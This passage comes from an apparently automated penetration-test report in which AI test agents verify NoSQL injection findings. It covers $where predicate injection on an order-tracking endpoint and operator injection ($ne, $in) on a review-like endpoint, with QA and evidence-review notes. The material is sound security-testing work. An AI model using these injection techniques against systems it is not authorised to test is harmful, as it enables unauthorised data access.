  hypothesis: The id path param is interpolated unsanitized into a MongoDB $where JS string; a quote-breaking predicate
    can force the query to always match (true) or never match (false), proving injection beyond simple truncation.
- step: 22
  path: /rest/track-order/:id
  hypothesis: Using a real order id as baseline, an injected && predicate in the quoted $where expression should
    preserve the match on true and suppress it on false, proving unsanitized interpolation.
```

**Test agent's explanation** (not proof)

```text
The id path parameter of GET /rest/track-order/:id is interpolated unsanitized into the MongoDB $where JS string expression. Using a real order id (5267-4c7a8049f7032a81, readable by admin-1) as baseline, injecting a quote-breaking && predicate that evaluates true preserved the matched record's totalPrice field (same value as baseline, length 351), while an && predicate evaluating false suppressed the match (empty/synthetic result, length 98). This held across two independent true/false pairs and was repeated twice, proving the attacker-controlled predicate directly alters the server-side JS evaluation, matching CWE-943 $where injection.
```

**Other observations** (not verified)

```text
The vulnerable sink allows boolean-style control over query matching via injected JS predicates in the $where clause, which could also allow costly server-side JS execution as noted in the finding.
Prerequisite read: GET /rest/order-history, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

not-reviewed. 1 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
The follow-up QA asked for produced a checked proof, which is not reviewed (VER-046).
QA interpretation from review 1. Step 18 (observed). account-1 has zero stored orders in order-history, so no baseline record exists for a predicate to selectively match/suppress.
QA interpretation from review 1. Step 3 (observed). A quote-breaking id caused a backend engine error (500), consistent with the id breaking out of the quoted $where string literal.
QA interpretation from review 1. Step 17 (open). All boolean true/false predicate probes (steps 7-16) returned identical length-88 bodies reflecting only the injected input itself, leaving open whether a true/false behavioral difference exists once a genuine matching record is available.
```

</details>
<details>
<summary>T-043 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-043 · variant variant-003: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-043: evidence review</summary>

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-043-bbfcbf5c0cd37dac-nosql-where-injection-in-order-tracking-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-042"></a>
<details>
<summary>T-042: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/track-order/:id
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 8
  path: /rest/track-order/:id
  hypothesis: The id path param is interpolated unsanitized into a MongoDB $where JS predicate (this.orderId ===
    'id'), so a true predicate matches all orders (multiple results) while a false predicate matches none (synthetic
    single placeholder result).
- step: 22
  path: /rest/track-order/:id
  hypothesis: Using a real orderId as baseline, the $where predicate 'this.orderId === "<id>"' matches that record;
    an AND-joined injected predicate then determines whether that single record is still returned (true) or suppressed
    (false), proving unsanitized interpolation into the $where JS predicate.
```

**Test agent's explanation** (not proof)

```text
The trackOrder route interpolates req.params.id unsanitized into a MongoDB $where JS predicate (this.orderId === '${id}'). Injecting a boolean AND-joined predicate after a valid orderId controls whether the matching record's _id is returned: true-predicate controls reproduced the baseline record's _id twice, false-predicate controls suppressed it (returned a synthetic placeholder without _id) twice, across two independent true/false pairs, proving the injected JS predicate is executed server-side as code rather than treated as literal data.
```

**Other observations** (not verified)

```text
The $where predicate executes arbitrary attacker-supplied JavaScript server-side; stricter input filtering (challenge disabled path) was not bypassed, but the unsanitized path remains reachable and exploitable.
Derived request: GET /rest/track-order/:id, resolved from the source before the test. Reason: server.ts:654 registers it for a handler of routes/trackOrder.ts
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-042-input-in-executable-nosql-predicate-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-097"></a>
<details>
<summary>T-097: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/products/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 12
  path: /rest/products/reviews
  hypothesis: 'The id field in POST /rest/products/reviews is used unvalidated as the _id predicate for findOne/update:
    a NoSQL operator object like {"$ne":<nonexistent-marked-id>} matches some real review (success), while {"$eq":<nonexistent-marked-id>}
    matches none (404), proving operator injection via behavioral difference.'
- step: 13
  path: /rest/products/reviews
  hypothesis: The id field in POST /rest/products/reviews is used unvalidated as the _id MongoDB predicate; a NoSQL
    operator object injected via bracket-style challenge (q[$in] style membership controls) changes which review
    matches, proving operator injection via behavioral difference (status/404 vs match).
```

**Test agent's explanation** (not proof)

```text
The error-probe control-character checks on the id input did not raise an engine error, and the subsequent boolean operator_challenge=nosql control set could not be evaluated cleanly: the baseline request (step 14) itself performed the 'like' action, consuming the like for that review, so the following true-control request with the same underlying id via $in (step 15) returned 403 'Not allowed' only because the review was already liked by this user from the baseline call, not as a disproof of injection. This state-consumption confound means the recorded control set does not establish a stable true/false split distinguishing injected operator behavior from ordinary behavior. No further identical write attempts remain within budget to re-run with a fresh, unliked review id. Source review (step 1) confirms req.body.id flows unvalidated into _id predicates for findOne/update, which is consistent with the finding's described mechanism, but behavioral-difference proof requires a clean confirmed control set which was not obtained here.
```

**Other observations** (not verified)

```text
Source at routes/likeProductReviews.ts:25 shows req.body.id used directly as _id in findOne/update without validation, consistent with the reported mechanism.
Control-character error probe (steps 5-8) found no engine-error difference between break and balance $regex payloads.
Boolean operator_challenge control set (steps 14-15) was confounded by the baseline request itself changing state (liking the review), making the true-control's 403 inconclusive rather than a disproof.
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
Experiment without proof: no syntax-breaking metacharacter raised a backend engine error; a generic failure or a validation message is not proof
Experiment without proof: the controls stopped at step 15, where control 'true #1' was refused (HTTP 403)
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 14 (observed). Baseline request with literal id successfully liked the review (likesCount 0->1, likedBy updated), which itself consumed the per-user like state for that review.
QA interpretation from review 1. Step 15 (open). Follow-up request with {$in:[literal id]} returned 403 'Not allowed', but this is confounded by step 14 already having liked the same review for this user, so it cannot distinguish injection-driven matching from ordinary re-like rejection.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>
